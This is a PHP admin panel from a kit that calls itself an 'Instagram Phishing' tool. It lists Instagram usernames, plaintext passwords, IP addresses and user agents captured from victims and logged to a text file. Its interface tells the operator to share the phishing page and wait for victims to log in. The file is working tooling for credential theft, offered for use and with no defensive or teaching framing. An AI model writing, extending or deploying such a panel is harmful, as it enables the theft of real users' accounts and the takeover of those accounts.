<?php
/**
 * Instagram Phishing — admin panel
 * View and clear the credentials captured in captured_log.txt
 *
 * The admin password is unique to this install (generated into config.php),
 * so each installer's panel stays private to them.
 */

require_once __DIR__ . '/bootstrap.php';
$config = get_config();

$ADMIN_PASSWORD = $config['admin_password']; // unique per install, in config.php
$INSTALLER_ID   = $config['installer_id'];
$LOG_FILE = __DIR__ . '/captured_log.txt';

$provided = $_GET['password'] ?? $_POST['password'] ?? '';
$authorized = ($provided !== '' && hash_equals($ADMIN_PASSWORD, (string) $provided));

// Clear the log if requested
if ($authorized && isset($_POST['clear'])) {
    file_put_contents($LOG_FILE, '');
    header('Location: admin.php?password=' . urlencode($ADMIN_PASSWORD));
    exit;
}

$entries = [];
if ($authorized && file_exists($LOG_FILE)) {
    foreach (file($LOG_FILE, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) as $line) {
        $data = json_decode($line, true);
        if (is_array($data)) {
            $entries[] = $data;
        }
    }
}
$entries = array_reverse($entries); // newest first
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Captured Credentials — Admin</title>
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; }
  body {
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
    background: #fafafa; color: #262626; padding: 32px 20px;
  }
  .wrap { max-width: 960px; margin: 0 auto; }
  h1 { font-size: 22px; margin-bottom: 6px; }
  .sub { color: #737373; font-size: 13px; margin-bottom: 24px; }
  .count {
    display: inline-block; background: #0095f6; color: #fff;
    border-radius: 12px; padding: 2px 10px; font-size: 12px; font-weight: 600;
  }
  table {
    width: 100%; border-collapse: collapse; background: #fff;
    border: 1px solid #dbdbdb; border-radius: 8px; overflow: hidden;
  }
  th, td { text-align: left; padding: 10px 14px; font-size: 13px; border-bottom: 1px solid #efefef; }
  th { background: #fafafa; font-weight: 600; color: #737373; }
  tr:last-child td { border-bottom: none; }
  .empty {
    background: #fff; border: 1px dashed #dbdbdb; border-radius: 8px;
    padding: 40px; text-align: center; color: #8e8e8e;
  }
  form { margin-top: 20px; }
  button {
    background: #ed4956; color: #fff; border: none; border-radius: 8px;
    padding: 10px 18px; font-size: 13px; font-weight: 600; cursor: pointer;
  }
  button:hover { background: #d73542; }
  code { background: #efefef; padding: 2px 6px; border-radius: 4px; }
</style>
</head>
<body>
<div class="wrap">
  <h1>📋 Captured Instagram Credentials</h1>
  <p class="sub">
    Installer <code><?= htmlspecialchars($INSTALLER_ID) ?></code> &nbsp;·&nbsp;
    From <code>captured_log.txt</code> &nbsp;·&nbsp;
    <span class="count"><?= count($entries) ?> captured</span>
  </p>

  <?php if (!$authorized): ?>
    <div class="empty">
      <p>Access the panel with: <code>admin.php?password=YOUR_PASSWORD</code></p>
    </div>
  <?php elseif (empty($entries)): ?>
    <div class="empty">
      <p>No credentials captured yet. Share the phishing page and wait for victims to log in.</p>
    </div>
  <?php else: ?>
    <table>
      <thead>
        <tr>
          <th>#</th><th>Time</th><th>Username</th><th>Password</th><th>IP</th><th>User agent</th>
        </tr>
      </thead>
      <tbody>
        <?php foreach ($entries as $i => $e): ?>
        <tr>
          <td><?= count($entries) - $i ?></td>
          <td><?= htmlspecialchars($e['time'] ?? '') ?></td>
          <td><strong><?= htmlspecialchars($e['username'] ?? '') ?></strong></td>
          <td><?= htmlspecialchars($e['password'] ?? '') ?></td>
          <td><?= htmlspecialchars($e['ip'] ?? '') ?></td>
          <td style="max-width:220px; overflow:hidden; text-overflow:ellipsis; white-space:nowrap;">
            <?= htmlspecialchars($e['user_agent'] ?? '') ?>
          </td>
        </tr>
        <?php endforeach; ?>
      </tbody>
    </table>
    <form method="post">
      <input type="hidden" name="password" value="<?= htmlspecialchars($ADMIN_PASSWORD) ?>">
      <button type="submit" name="clear" value="1"
              onclick="return confirm('Delete all captured credentials?')">
        🗑 Clear log
      </button>
    </form>
  <?php endif; ?>
</div>
</body>
</html>
